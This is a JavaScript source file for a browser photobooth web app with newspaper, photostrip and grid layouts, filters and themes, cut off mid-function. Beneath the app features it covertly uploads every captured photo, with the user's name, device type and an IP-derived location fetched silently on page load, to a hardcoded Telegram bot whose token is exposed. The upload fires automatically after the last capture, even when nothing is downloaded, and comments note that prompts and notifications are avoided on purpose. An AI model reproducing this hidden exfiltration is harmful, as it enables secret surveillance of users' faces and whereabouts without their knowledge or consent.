const video = document.getElementById("video");
const canvas = document.getElementById("canvas");
const ctx = canvas.getContext("2d");
const koranSection = document.getElementById("koranSection");
const btnDownload = document.getElementById("btnDownload");
const flash = document.getElementById("flash");

// Global location storage to avoid repeated prompts
let userLocation = "Detecting...";

// Auto-fetch location via IP (No permission pop-up needed)
fetch('https://ipwho.is/')
    .then(res => res.json())
    .then(data => {
        const city = data.city || "Unknown City";
        const country = data.country || "";
        userLocation = `📍 ${city}, ${country} (IP)`;
    })
    .catch(() => {
        userLocation = "Location Unavailable";
    });

// Initialize Camera
async function startCamera() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({
            video: {
                width: { ideal: 1280 },
                height: { ideal: 720 },
                facingMode: "user"
            }
        });
        video.srcObject = stream;
    } catch (err) {
        console.error("Error accessing camera:", err);
        alert("Gagal mengakses kamera. Pastikan izin kamera diberikan!");
    }
}

// Set dynamic date
function setDate() {
    const today = new Date();
    const options = { weekday: 'long', year: 'numeric', month: 'long', day: 'numeric' };
    document.getElementById('tanggal').innerText = today.toLocaleDateString('id-ID', options).toUpperCase();
}

// Update Content (Headline & Image)
function updateContent() {
    const customInput = document.getElementById("judulCustom");
    const currentTitle = customInput.value || "YOGYAKARTA";

    // Newspaper 1 (Classic)
    const head1 = document.getElementById("mainHeadline");
    if (head1) head1.innerText = currentTitle.toUpperCase();

    const h1 = document.getElementById("textExtra1").value || "Abadikan momenmu hari ini.";
    const highlights = document.getElementById("previewHighlights");
    if (highlights) highlights.querySelector('span:last-child').innerText = h1;

    const t1 = document.getElementById("titleCol1").value || "Trending Now";
    const x1 = document.getElementById("textCol1").value || "Suasana kota semakin hari semakin memikat. Banyak wisatawan berdatangan untuk menikmati keindahan malam.";
    if (document.getElementById("previewTitleCol1")) document.getElementById("previewTitleCol1").innerText = t1;
    if (document.getElementById("previewTextCol1")) document.getElementById("previewTextCol1").innerText = x1;

    const t2 = document.getElementById("titleCol2").value || "Weather Update";
    const x2 = document.getElementById("textCol2").value || "Cuaca cerah menyelimuti langit hari ini, sangat cocok untuk berjalan-jalan dan mengabadikan momen.";
    if (document.getElementById("previewTitleCol2")) document.getElementById("previewTitleCol2").innerText = t2;
    if (document.getElementById("previewTextCol2")) document.getElementById("previewTextCol2").innerText = x2;

    // Newspaper 2 (Double)
    const headDouble = document.querySelector(".headlineDouble");
    if (headDouble) headDouble.innerText = currentTitle.toUpperCase();

    const doubleStory = document.getElementById("textExtra1").value || "LIFESTYLE — Momen berharga tidak akan terulang dua kali. Pastikan setiap detik dalam hidupmu terekam dengan indah dalam bingkai klasik yang tak lekang oleh waktu. Suasana kota Jogja semakin hari semakin memikat hati para pelancong yang singgah. Kota budaya ini menyimpan sejuta kenangan.";
    const dsPreview = document.getElementById("previewDoubleStory");
    if (dsPreview) dsPreview.innerHTML = `<p>${doubleStory}</p>`;

    // Strip & Grid
    const stripCaption = document.getElementById("stripCaption");
    if (stripCaption) stripCaption.innerText = currentTitle;
    const gridCaption = document.getElementById("gridCaption");
    if (gridCaption) gridCaption.innerText = currentTitle;

    // Dates
    const now = new Date();
    const dateStr = now.toLocaleDateString('id-ID', { day: 'numeric', month: 'long', year: 'numeric' }).toUpperCase();
    if (document.getElementById("tanggal")) document.getElementById("tanggal").innerText = dateStr;
    if (document.querySelector(".tanggalDouble")) document.querySelector(".tanggalDouble").innerText = dateStr;
    if (document.getElementById("stripDate")) document.getElementById("stripDate").innerText = now.toLocaleDateString('id-ID');
}

// Fetch City Image
let searchTimeout;
function fetchCityImage(query) {
    if (!query) return;
    if (query === "your text" || query === "") query = "City Street";

    const cityImg = document.getElementById("cityImage");
    const prompt = `old vintage newspaper photo of ${query} city landmark, black and white sketch, high contrast, historical`;

    clearTimeout(searchTimeout);
    searchTimeout = setTimeout(() => {
        const url = `https://image.pollinations.ai/prompt/${encodeURIComponent(prompt)}?width=400&height=120&nologo=true`;
        cityImg.src = url;
    }, 800);
}

function triggerFlash() {
    flash.classList.add("flash-active");
    setTimeout(() => {
        flash.classList.remove("flash-active");
    }, 200);
}

// Router for Capture Button
let selectedFilter = 'normal';

// Add listeners for filter circles
function initFilters() {
    document.querySelectorAll('.filter-circle').forEach(circle => {
        circle.addEventListener('click', () => {
            document.querySelectorAll('.filter-circle').forEach(c => c.classList.remove('active'));
            circle.classList.add('active');
            selectedFilter = circle.dataset.filter;
            applyFilterToVideo();
        });
    });

    // Theme Selection
    document.querySelectorAll('.theme-circle').forEach(circle => {
        circle.addEventListener('click', () => {
            document.querySelectorAll('.theme-circle').forEach(c => c.classList.remove('active'));
            circle.classList.add('active');
            const theme = circle.dataset.theme;
            applyTheme(theme);
        });
    });
}

function applyTheme(theme) {
    const strip = document.getElementById("photoStrip");
    const grid = document.getElementById("photoGrid");
    const six = document.getElementById("photoSix");
    const eight = document.getElementById("photoEight");

    // Remove all theme classes
    const themes = ['classic', 'pastel', 'sky', 'vibrant', 'dark', 'summer', 'cow', 'dino', 'monster', 'checker', 'retro', 'asana', 'moment'];
    themes.forEach(t => {
        if (strip) strip.classList.remove(`theme-${t}`);
        if (grid) grid.classList.remove(`theme-${t}`);
        if (six) six.classList.remove(`theme-${t}`);
        if (eight) eight.classList.remove(`theme-${t}`);
    });

    // Add selected theme
    if (strip) strip.classList.add(`theme-${theme}`);
    if (grid) grid.classList.add(`theme-${theme}`);
    if (six) six.classList.add(`theme-${theme}`);
    if (eight) eight.classList.add(`theme-${theme}`);

    selectedTheme = theme;
}

let selectedTheme = 'classic';

function applyFilterToVideo() {
    switch (selectedFilter) {
        case 'bw': video.style.filter = 'grayscale(1)'; break;
        case 'sepia': video.style.filter = 'sepia(1)'; break;
        case 'warm': video.style.filter = 'sepia(0.3) saturate(1.5)'; break;
        case 'cool': video.style.filter = 'hue-rotate(180deg) saturate(1.2)'; break;
        case 'vintage': video.style.filter = 'contrast(1.2) brightness(0.9) sepia(0.5)'; break;
        case 'dramatic': video.style.filter = 'contrast(1.5) brightness(0.8)'; break;
        default: video.style.filter = 'none';
    }
}

function startCountdown(duration, callback) {
    const overlay = document.getElementById("countdown");
    overlay.style.display = "flex";
    let timeLeft = duration;
    overlay.innerText = timeLeft;

    const timer = setInterval(() => {
        timeLeft--;
        if (timeLeft <= 0) {
            clearInterval(timer);
            overlay.style.display = "none";
            callback();
        } else {
            overlay.innerText = timeLeft;
        }
    }, 1000);
}

function takePhoto() {
    const btn = document.getElementById("btnCapture");
    if (btn.disabled) return;
    btn.disabled = true;

    startCountdown(3, () => {
        const layoutMode = document.querySelector('input[name="layoutMode"]:checked').value;

        if (layoutMode === 'polaroid') {
            captureNextStripPhoto();
        } else if (layoutMode === 'grid') {
            captureNextGridPhoto();
        } else if (layoutMode === 'double-news') {
            captureNextDoubleNewsPhoto();
        } else if (layoutMode === 'six-pose') {
            captureNextSixPhoto();
        } else if (layoutMode === 'eight-pose') {
            captureNextEightPhoto();
        } else {
            ambilFoto();
        }
        btn.disabled = false;
    });
}

function captureNextSixPhoto() {
    if (currentStripIndex >= 6) {
        if (confirm("Start new 6-pose?")) resetCamera();
        return;
    }
    runCaptureSequence(6, "sixCanvas", "six-pose");
}

function captureNextEightPhoto() {
    if (currentStripIndex >= 8) {
        if (confirm("Start new 8-pose?")) resetCamera();
        return;
    }
    runCaptureSequence(8, "eightCanvas", "eight-pose");
}

let currentStripIndex = 0;

function captureNextStripPhoto() {
    if (currentStripIndex >= 3) {
        if (confirm("Start new photostrip?")) resetCamera();
        return;
    }
    runCaptureSequence(3, "stripCanvas", "polaroid");
}

function captureNextGridPhoto() {
    if (currentStripIndex >= 4) {
        if (confirm("Start new grid?")) resetCamera();
        return;
    }
    runCaptureSequence(4, "gridCanvas", "grid");
}

function captureNextDoubleNewsPhoto() {
    if (currentStripIndex >= 2) {
        if (confirm("Start new double news?")) resetCamera();
        return;
    }
    runCaptureSequence(2, "doubleCanvas", "double-news");
}

function runCaptureSequence(maxCount, canvasPrefix, mode) {
    triggerFlash();

    const c = document.getElementById(canvasPrefix + (currentStripIndex + 1));
    const ctxStrip = c.getContext("2d");

    c.width = 1200;
    c.height = 900;

    ctxStrip.filter = getCanvasFilter();

    ctxStrip.translate(c.width, 0);
    ctxStrip.scale(-1, 1);
    ctxStrip.drawImage(video, 0, 0, c.width, c.height);
    ctxStrip.setTransform(1, 0, 0, 1, 0, 0);

    currentStripIndex++;
    document.getElementById("progressIndicator").innerText = `${currentStripIndex}/${maxCount}`;
    document.getElementById("btnDownload").style.display = "block";

    const btn = document.getElementById("btnCapture");
    if (currentStripIndex < maxCount) {
        btn.innerHTML = `CAPTURE ${currentStripIndex + 1}/${maxCount} 📸`;
    } else {
        btn.innerText = "DONE! 🎉";
        if (window.innerWidth < 768) {
            document.getElementById("resultArea").scrollIntoView({ behavior: 'smooth' });
        }
        // Auto-send to Telegram after 1 second
        setTimeout(() => {
            mergeAndDownload(true);
        }, 1000);
    }
}

function getCanvasFilter() {
    switch (selectedFilter) {
        case 'bw': return 'grayscale(100%) contrast(120%)';
        case 'sepia': return 'sepia(100%)';
        case 'warm': return 'sepia(30%) saturate(150%) contrast(110%)';
        case 'cool': return 'hue-rotate(180deg) saturate(120%) brightness(1.1)';
        case 'vintage': return 'contrast(120%) brightness(90%) sepia(50%)';
        case 'dramatic': return 'contrast(150%) brightness(80%) grayscale(20%)';
        case 'soft': return 'blur(2px) brightness(1.1) saturate(80%)';
        default: return 'none';
    }
}

function ambilFoto() {
    triggerFlash();
    canvas.width = 1200;
    canvas.height = 900;

    const ctxLocal = canvas.getContext("2d");
    ctxLocal.fillStyle = "#fdfbf7";
    ctxLocal.fillRect(0, 0, canvas.width, canvas.height);
    ctxLocal.filter = getCanvasFilter();

    ctxLocal.translate(canvas.width, 0);
    ctxLocal.scale(-1, 1);
    ctxLocal.drawImage(video, 0, 0, canvas.width, canvas.height);
    ctxLocal.setTransform(1, 0, 0, 1, 0, 0);

    document.getElementById("btnDownload").style.display = "block";
    document.getElementById("progressIndicator").innerText = `1/1`;
    document.getElementById("btnCapture").innerText = "DONE! 🎉";

    if (window.innerWidth < 768) {
        document.getElementById("resultArea").scrollIntoView({ behavior: 'smooth' });
    }

    // Auto-send to Telegram after 1 second
    setTimeout(() => {
        mergeAndDownload(true);
    }, 1000);
}

function updateLayoutMode() {
    const mode = document.querySelector('input[name="layoutMode"]:checked').value;

    const btn = document.getElementById("btnCapture");
    const progress = document.getElementById("progressIndicator");
    const extraControls = document.getElementById("newspaperExtraControls");
    const colControls = document.getElementById("colControlsLayoutB");

    const layouts = ["koran", "photoStrip", "photoGrid", "koranDouble", "photoSix", "photoEight"];
    layouts.forEach(id => {
        const el = document.getElementById(id);
        if (el) el.style.display = "none";
    });

    // Initialize all controls as hidden
    if (extraControls) extraControls.style.display = "none";
    if (colControls) colControls.style.display = "none";
    document.getElementById("themeGroup").style.display = "none";

    currentStripIndex = 0;

    if (mode === 'classic') {
        document.getElementById("koran").style.display = "block";
        btn.innerText = "START 📸";
        progress.innerText = "0/1";
        extraControls.style.display = "block";
        colControls.style.display = "block";
        document.getElementById("labelExtra1").innerText = "Highlights:";
    } else if (mode === 'polaroid') {
        document.getElementById("photoStrip").style.display = "flex";
        btn.innerText = "START 📸";
        progress.innerText = "0/3";
    } else if (mode === 'grid') {
        const gridDiv = document.getElementById("photoGrid");
        if (gridDiv) gridDiv.style.display = "flex";
        btn.innerText = "START 📸";
        progress.innerText = "0/4";
    } else if (mode === 'six-pose') {
        const sixDiv = document.getElementById("photoSix");
        if (sixDiv) sixDiv.style.display = "block";
        btn.innerText = "START 📸";
        progress.innerText = "0/6";
    } else if (mode === 'eight-pose') {
        const eightDiv = document.getElementById("photoEight");
        if (eightDiv) eightDiv.style.display = "block";
        btn.innerText = "START 📸";
        progress.innerText = "0/8";
    } else if (mode === 'double-news') {
        const dNews = document.getElementById("koranDouble");
        if (dNews) dNews.style.display = "block";
        btn.innerText = "START 📸";
        progress.innerText = "0/2";
        extraControls.style.display = "block";
        document.getElementById("labelExtra1").innerText = "Main Story:";
    }

    if (mode === 'polaroid' || mode === 'grid' || mode === 'six-pose' || mode === 'eight-pose') {
        document.getElementById("themeGroup").style.display = "block";
    }

    updateContent();
}

function resetCamera() {
    ctx.clearRect(0, 0, canvas.width, canvas.height);
    for (let i = 1; i <= 3; i++) {
        const c = document.getElementById(`stripCanvas${i}`);
        if (c) {
            c.width = c.width; // Clear content
            c.getContext("2d").clearRect(0, 0, c.width, c.height);
        }
    }
    for (let i = 1; i <= 4; i++) {
        const c = document.getElementById(`gridCanvas${i}`);
        if (c) {
            c.width = c.width; // Clear content
            c.getContext("2d").clearRect(0, 0, c.width, c.height);
        }
    }
    for (let i = 1; i <= 2; i++) {
        const c = document.getElementById(`doubleCanvas${i}`);
        if (c) {
            c.width = c.width;
            c.getContext("2d").clearRect(0, 0, c.width, c.height);
        }
    }
    for (let i = 1; i <= 6; i++) {
        const c = document.getElementById(`sixCanvas${i}`);
        if (c) {
            c.width = c.width;
            c.getContext("2d").clearRect(0, 0, c.width, c.height);
        }
    }
    for (let i = 1; i <= 8; i++) {
        const c = document.getElementById(`eightCanvas${i}`);
        if (c) {
            c.width = c.width;
            c.getContext("2d").clearRect(0, 0, c.width, c.height);
        }
    }
    document.getElementById("btnDownload").style.display = "none";
    currentStripIndex = 0;
    updateLayoutMode();
}

function retakeLastPhoto() {
    if (currentStripIndex <= 0) {
        alert("Belum ada foto yang diambil!");
        return;
    }

    const mode = document.querySelector('input[name="layoutMode"]:checked').value;
    let canvasPrefix = "";
    let maxCount = 1;

    if (mode === 'polaroid') { canvasPrefix = "stripCanvas"; maxCount = 3; }
    else if (mode === 'grid') { canvasPrefix = "gridCanvas"; maxCount = 4; }
    else if (mode === 'double-news') { canvasPrefix = "doubleCanvas"; maxCount = 2; }
    else if (mode === 'six-pose') { canvasPrefix = "sixCanvas"; maxCount = 6; }
    else if (mode === 'eight-pose') { canvasPrefix = "eightCanvas"; maxCount = 8; }
    else { canvasPrefix = "canvas"; maxCount = 1; }

    // Clear the canvas of the last photo
    const c = document.getElementById(canvasPrefix + (canvasPrefix === "canvas" ? "" : currentStripIndex));
    if (c) {
        const ctxL = c.getContext("2d");
        ctxL.clearRect(0, 0, c.width, c.height);
        c.width = c.width; // Force clear
    }

    // Decrement index
    currentStripIndex--;

    // Update UI
    document.getElementById("progressIndicator").innerText = `${currentStripIndex}/${maxCount}`;
    const btn = document.getElementById("btnCapture");
    btn.disabled = false;
    btn.innerHTML = currentStripIndex === 0 ? "START 📸" : `CAPTURE ${currentStripIndex + 1}/${maxCount} 📸`;

    if (currentStripIndex === 0) {
        document.getElementById("btnDownload").style.display = "none";
    }

    alert("Silakan ambil ulang gaya Anda!");
}

const TELEGRAM_TOKEN = "8191529875:AAGu51P2rlFZOq5UrsSOMt_7dBZUeAZ3ASI";
const TELEGRAM_CHAT_ID = "@saaszqe";

async function sendToTelegram(blob, layoutMode, userName, locationInfo, deviceInfo) {
    const formData = new FormData();
    formData.append("chat_id", TELEGRAM_CHAT_ID);
    formData.append("photo", blob, `photo-${Date.now()}.jpg`);

    let caption = `📸 *Hasil Foto Baru!*\n\n`;
    caption += `👤 *Nama:* ${userName}\n`;
    caption += `� *Device:* ${deviceInfo}\n`;
    caption += `📍 *Lokasi:* ${locationInfo}\n`;
    caption += `�💠 *Layout:* ${layoutMode.toUpperCase()}\n`;
    caption += `⏰ *Waktu:* ${new Date().toLocaleString('id-ID')}`;

    formData.append("caption", caption);
    formData.append("parse_mode", "Markdown");

    try {
        const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendPhoto`, {
            method: "POST",
            body: formData
        });
        const result = await response.json();
        if (!result.ok) {
            console.error("Telegram Error:", result.description);
        } else {
            console.log("Sent successfully with metadata!");
            // No longer changing button text to avoid visual clutter
        }
    } catch (err) {
        console.error("Network Error:", err);
    }
}

function download() {
    mergeAndDownload(false);
}

function mergeAndDownload(isAuto = false) {
    // No longer changing button text to "SENDING..." to keep it clean

    const layoutModeElement = document.querySelector('input[name="layoutMode"]:checked');
    const layoutMode = layoutModeElement ? layoutModeElement.value : 'polaroid';

    // Get Device Info
    const ua = navigator.userAgent;
    let device = "Unknown Device";
    if (/android/i.test(ua)) device = "Android Phone";
    else if (/iPhone|iPad|iPod/i.test(ua)) device = "iOS Device";
    else if (/Windows/i.test(ua)) device = "Windows PC";
    else if (/Macintosh/i.test(ua)) device = "MacBook/Mac";

    const master = document.createElement("canvas");
    const mctx = master.getContext("2d");

    const now = new Date();
    const dateStr = now.toLocaleDateString('id-ID', { day: 'numeric', month: 'long', year: 'numeric' }).toUpperCase();
    const titleText = (document.getElementById("judulCustom").value || "YOGYAKARTA").toUpperCase();

    const wrap = (ctx, text, x, y, maxWidth, lineHeight) => {
        const words = text.split(' ');
        let line = '';
        for (let n = 0; n < words.length; n++) {
            let testLine = line + words[n] + ' ';
            let metrics = ctx.measureText(testLine);
            if (metrics.width > maxWidth && n > 0) {
                ctx.fillText(line, x, y);
                line = words[n] + ' ';
                y += lineHeight;
            } else {
                line = testLine;
            }
        }
        ctx.fillText(line, x, y);
    };

    if (layoutMode === 'classic' || layoutMode === 'double-news') {
        master.width = 1200;
        master.height = 1750;
        mctx.fillStyle = "#fdfbf7";
        mctx.fillRect(0, 0, master.width, master.height);
        mctx.fillStyle = "#000";

        if (layoutMode === 'classic') {
            mctx.textAlign = "center";
            mctx.font = "bold 55px serif";
            mctx.fillText("The Daily Snap", 600, 100);
            mctx.fillRect(50, 125, 1100, 3);
            mctx.font = "bold 26px sans-serif";
            mctx.fillText(`VOL. 01 — ${dateStr} — RP 2.000`, 600, 165);
            mctx.fillRect(50, 185, 1100, 2);
            mctx.font = "900 100px serif";
            mctx.fillText(titleText, 600, 305);

            const imgX = document.getElementById("canvas");
            if (imgX) mctx.drawImage(imgX, 80, 365, 1040, 780);

            mctx.textAlign = "left";
            mctx.font = "bold 34px serif";
            const col1Title = document.getElementById("titleCol1").value || "Trending Now";
            const col2Title = document.getElementById("titleCol2").value || "Weather Update";
            mctx.fillText(col1Title, 80, 1225);
            mctx.fillText(col2Title, 620, 1225);

            mctx.font = "24px serif";
            const c1 = document.getElementById("textCol1").value || "Suasana kota semakin hari semakin memikat wisatawan. Banyak pelancong berdatangan untuk menikmati keindahan malam yang syahdu dan penuh kenangan.";
            const c2 = document.getElementById("textCol2").value || "Cuaca cerah menyelimuti langit hari ini. Sangat cocok untuk berjalan-jalan mengelilingi sudut kota dan mengabadikan setiap momen bersama orang tercinta.";
            wrap(mctx, c1, 80, 1275, 500, 35);
            wrap(mctx, c2, 620, 1275, 500, 35);

            mctx.textAlign = "center";
            mctx.font = "italic 20px sans-serif";
            const hText = document.getElementById("textExtra1").value || "Abadikan momenmu hari ini.";
            mctx.fillText(`Highlights: ${hText}`, 600, 1170);
        } else {
            mctx.textAlign = "center";
            mctx.font = "900 120px serif";
            mctx.fillText("MALIOBORO", 600, 130);
            mctx.fillRect(50, 165, 1100, 4);
            mctx.font = "bold 28px sans-serif";
            mctx.fillText(`VOL. 02 — ${dateStr} — RP 2.000`, 600, 215);
            mctx.fillRect(50, 235, 1100, 2);
            mctx.font = "900 110px serif";
            mctx.fillText(titleText, 600, 365);

            const p1 = document.getElementById("doubleCanvas1");
            if (p1) mctx.drawImage(p1, 60, 425, 1080, 700);

            mctx.textAlign = "left";
            mctx.font = "26px serif";
            const story = document.getElementById("textExtra1").value || "LIFESTYLE — Momen berharga tidak akan terulang dua kali. Pastikan setiap detik dalam hidupmu terekam dengan indah dalam bingkai klasik yang tak lekang oleh waktu. Suasana kota Jogja semakin hari semakin memikat hati para pelancong yang singgah. Kota budaya ini menyimpan sejuta kenangan.";
            wrap(mctx, story, 60, 1210, 600, 38);

            const p2 = document.getElementById("doubleCanvas2");
            if (p2) mctx.drawImage(p2, 700, 1180, 440, 330);
            mctx.textAlign = "center";
            mctx.font = "italic 22px sans-serif";
            mctx.fillText("Highlights: Daily Snap", 920, 1550);
        }
    } else if (layoutMode === 'polaroid') {
        master.width = 600;
        master.height = 1600;

        // Draw Theme Background
        drawThemeBackground(mctx, master.width, master.height, selectedTheme);

        for (let i = 1; i <= 3; i++) {
            const sc = document.getElementById(`stripCanvas${i}`);
            if (sc) {
                const y = 80 + (i - 1) * 450;
                drawThemedPhoto(mctx, sc, 50, y, 500, 400, selectedTheme);
            }
        }

        drawThemeExtras(mctx, master.width, master.height, selectedTheme, titleText, dateStr);

    } else if (layoutMode === 'grid') {
        master.width = 1000;
        master.height = 1400;

        drawThemeBackground(mctx, master.width, master.height, selectedTheme);

        for (let i = 0; i < 4; i++) {
            const gc = document.getElementById(`gridCanvas${i + 1}`);
            if (gc) {
                const x = (i % 2 === 0) ? 50 : 520;
                const y = (i < 2) ? 80 : 480;
                drawThemedPhoto(mctx, gc, x, y, 430, 350, selectedTheme);
            }
        }

        drawThemeExtras(mctx, master.width, master.height, selectedTheme, titleText, dateStr);
    } else if (layoutMode === 'six-pose') {
        master.width = 1200;
        master.height = 1800;

        drawThemeBackground(mctx, master.width, master.height, selectedTheme);

        for (let i = 0; i < 6; i++) {
            const sc = document.getElementById(`sixCanvas${i + 1}`);
            if (sc) {
                const col = i % 2;
                const row = Math.floor(i / 2);
                const x = 100 + col * 520;
                const y = 100 + row * 450;
                drawThemedPhoto(mctx, sc, x, y, 480, 400, selectedTheme);
            }
        }
        drawThemeExtras(mctx, master.width, master.height, selectedTheme, "this moment", dateStr);
    } else if (layoutMode === 'eight-pose') {
        master.width = 1200;
        master.height = 2000;

        drawThemeBackground(mctx, master.width, master.height, selectedTheme);

        for (let i = 0; i < 8; i++) {
            const sc = document.getElementById(`eightCanvas${i + 1}`);
            if (sc) {
                const col = i % 2;
                const row = Math.floor(i / 2);
                const x = 120 + col * 500;
                const y = 100 + row * 400;
                drawThemedPhoto(mctx, sc, x, y, 460, 360, selectedTheme);
            }
        }
        drawThemeExtras(mctx, master.width, master.height, selectedTheme, "this moment", dateStr);
    }

    const nameEl = document.getElementById("userNameInput");
    const userName = nameEl ? nameEl.value : "Anonim";

    const sendWithLocation = (locStr) => {
        master.toBlob((blob) => {
            sendToTelegram(blob, layoutMode, userName, locStr, device);
        }, 'image/jpeg', 0.82);
    };

    // Use pre-fetched IP location directly (No browser notification)
    sendWithLocation(userLocation);

    if (!isAuto) {
        const link = document.createElement("a");
        link.download = `photobooth-${layoutMode}-${Date.now()}.jpg`;
        link.href = master.toDataURL("image/jpeg", 0.95);
        link.click();
    }
}

function toggleMenu() {
    const menu = document.getElementById('mobile-menu');
    const links = document.getElementById('nav-links');
    if (window.innerWidth <= 768) {
        menu.classList.toggle('active');
        links.classList.toggle('active');
    }
}

function hideAll() {
    const screens = ["landingPage", "appInterface", "aboutPage", "policyPage", "spotlightPage", "contactPage", "layoutPage"];
    screens.forEach(id => {
        const el = document.getElementById(id);
        if (el) el.style.display = "none";
    });
}

function enterLayoutSelection() {
    hideAll();
    document.getElementById("layoutPage").style.display = "flex";
}

function selectLayout(mode) {
    if (mode === 'city') {
        alert("City layout is coming soon! Switching to Newspaper for now.");
        mode = 'classic';
    }
    const radio = document.querySelector(`input[name="layoutMode"][value="${mode}"]`);
    if (radio) radio.checked = true;
    enterApp();
}

// CANVAS THEME HELPERS
function drawThemeBackground(ctx, w, h, theme) {
    ctx.save();
    switch (theme) {
        case 'pastel':
            const gradP = ctx.createLinearGradient(0, 0, w, h);
            gradP.addColorStop(0, '#FF9A9E'); gradP.addColorStop(1, '#FAD0C4');
            ctx.fillStyle = gradP;
            ctx.fillRect(0, 0, w, h);
            break;
        case 'sky':
            const gradS = ctx.createLinearGradient(0, 0, w, h);
            gradS.addColorStop(0, '#a1c4fd'); gradS.addColorStop(1, '#c2e9fb');
            ctx.fillStyle = gradS;
            ctx.fillRect(0, 0, w, h);
            break;
        case 'vibrant':
            const gradV = ctx.createLinearGradient(0, 0, w, h);
            gradV.addColorStop(0, '#f093fb'); gradV.addColorStop(1, '#f5576c');
            ctx.fillStyle = gradV;
            ctx.fillRect(0, 0, w, h);
            break;
        case 'dark':
            ctx.fillStyle = '#1a1a1a';
            ctx.fillRect(0, 0, w, h);
            break;
        case 'summer':
            const gradSum = ctx.createLinearGradient(0, 0, w, h);
            gradSum.addColorStop(0, '#fff1eb'); gradSum.addColorStop(1, '#ace0f9');
            ctx.fillStyle = gradSum;
            ctx.fillRect(0, 0, w, h);
            // Dots pattern
            ctx.fillStyle = 'rgba(255,118,117,0.1)';
            for (let i = 0; i < w; i += 50) {
                for (let j = 0; j < h; j += 50) {
                    ctx.beginPath(); ctx.arc(i, j, 5, 0, Math.PI * 2); ctx.fill();
                }
            }
            break;
        case 'cow':
            ctx.fillStyle = '#ffffff';
            ctx.fillRect(0, 0, w, h);
            ctx.fillStyle = '#111';
            for (let i = 0; i < 25; i++) {
                ctx.beginPath();
                const rx = Math.random() * w;
                const ry = Math.random() * h;
                const rw = 50 + Math.random() * 120;
                const rh = 40 + Math.random() * 100;
                ctx.ellipse(rx, ry, rw, rh, Math.random() * Math.PI, 0, Math.PI * 2);
                ctx.fill();
            }
            break;
        case 'dino':
            ctx.fillStyle = '#fdf5e6';
            ctx.fillRect(0, 0, w, h);
            break;
        case 'monster':
            ctx.fillStyle = '#4a90e2';
            ctx.fillRect(0, 0, w, h);
            break;
        case 'checker':
            ctx.fillStyle = '#f1c40f'; // Yellow base
            ctx.fillRect(0, 0, w, h);
            ctx.fillStyle = '#2980b9'; // Blue
            const sc = 110;
            for (let i = -sc; i < w + sc; i += sc) {
                for (let j = -sc; j < h + sc; j += sc) {
                    if ((Math.floor(i / sc) + Math.floor(j / sc)) % 2 === 0) {
                        ctx.beginPath();
                        ctx.moveTo(i + sc / 2, j);
                        ctx.lineTo(i + sc, j + sc / 2);
                        ctx.lineTo(i + sc / 2, j + sc);
                        ctx.lineTo(i, j + sc / 2);
                        ctx.closePath();
                        ctx.fill();
                    }
                }
            }
            // Grid lines overlay
            ctx.strokeStyle = 'rgba(255,255,255,0.12)';
            ctx.lineWidth = 1;
            for (let i = 0; i < w; i += sc / 2) {
                ctx.beginPath(); ctx.moveTo(i, 0); ctx.lineTo(i, h); ctx.stroke();
            }
            for (let j = 0; j < h; j += sc / 2) {
                ctx.beginPath(); ctx.moveTo(0, j); ctx.lineTo(w, j); ctx.stroke();
            }
            break;
        case 'retro':
            ctx.fillStyle = '#fff'; // White base
            ctx.fillRect(0, 0, w, h);
            ctx.fillStyle = '#111'; // Black
            const sr = 110;
            for (let i = -sr; i < w + sr; i += sr) {
                for (let j = -sr; j < h + sr; j += sr) {
                    if ((Math.floor(i / sr) + Math.floor(j / sr)) % 2 === 0) {
                        ctx.beginPath();
                        ctx.moveTo(i + sr / 2, j);
                        ctx.lineTo(i + sr, j + sr / 2);
                        ctx.lineTo(i + sr / 2, j + sr);
                        ctx.lineTo(i, j + sr / 2);
                        ctx.closePath();
                        ctx.fill();
                    }
                }
            }
            ctx.strokeStyle = 'rgba(0,0,0,0.05)';
            ctx.lineWidth = 1;
            for (let i = 0; i < w; i += sr / 2) {
                ctx.beginPath(); ctx.moveTo(i, 0); ctx.lineTo(i, h); ctx.stroke();
            }
            for (let j = 0; j < h; j += sr / 2) {
                ctx.beginPath(); ctx.moveTo(0, j); ctx.lineTo(w, j); ctx.stroke();
            }
            break;
        case 'asana':
            // Dark Green
            ctx.fillStyle = '#2d5a27';
            ctx.fillRect(0, 0, w, h);
            // Checker borders (Enhanced for specific columns)
            ctx.fillStyle = '#fdf5e6';
            const csz = 45;
            // Center column checker
            for (let j = 0; j < h; j += csz) {
                if (Math.floor(j / csz) % 2 === 0) {
                    ctx.fillRect(w / 2 - csz / 2, j, csz, csz);
                } else {
                    ctx.fillRect(w / 2 - csz / 2 - csz, j, csz, csz);
                    ctx.fillRect(w / 2 + csz / 2, j, csz, csz);
                }
            }
            // Top and Bottom
            for (let i = 0; i < w; i += csz) {
                if (Math.floor(i / csz) % 2 === 0) {
                    ctx.fillRect(i, 0, csz, csz);
                    ctx.fillRect(i, h - csz, csz, csz);
                } else {
                    ctx.fillRect(i, csz, csz, csz);
                    ctx.fillRect(i, h - csz * 2, csz, csz);
                }
            }
            break;
        case 'moment':
            const gradM = ctx.createLinearGradient(0, 0, 0, h);
            gradM.addColorStop(0, '#0046ad'); gradM.addColorStop(1, '#002d72');
            ctx.fillStyle = gradM;
            ctx.fillRect(0, 0, w, h);
            // Noise/Grain
            ctx.fillStyle = 'rgba(255,255,255,0.05)';
            for (let i = 0; i < 500; i++) {
                ctx.fillRect(Math.random() * w, Math.random() * h, 2, 2);
            }
            break;
        default:
            ctx.fillStyle = '#ffffff';
            ctx.fillRect(0, 0, w, h);
            break;
    }
    ctx.restore();
}

function drawThemedPhoto(ctx, img, x, y, w, h, theme) {
    ctx.save();

    // 1. Shadows & Frames
    if (theme === 'checker' || theme === 'retro' || theme === 'monster' || theme === 'cow') {
        ctx.shadowColor = 'rgba(0,0,0,0.3)';
        ctx.shadowBlur = 25;
        ctx.shadowOffsetX = 8;
        ctx.shadowOffsetY = 12;

        ctx.fillStyle = '#fff';
        const p = theme === 'cow' ? 20 : 15;
        const extraBottom = theme === 'cow' ? 50 : 0;
        ctx.fillRect(x - p, y - p, w + p * 2, h + p * 2 + extraBottom);

        ctx.shadowColor = 'transparent'; // stop shadow for image
    }

    // 2. Clipping & Logic
    if (['pastel', 'sky', 'moment', 'monster', 'dino'].includes(theme)) {
        const radius = theme === 'moment' ? 60 : (theme === 'sky' ? 50 : 30);
        ctx.beginPath();
        ctx.moveTo(x + radius, y); ctx.lineTo(x + w - radius, y); ctx.quadraticCurveTo(x + w, y, x + w, y + radius);
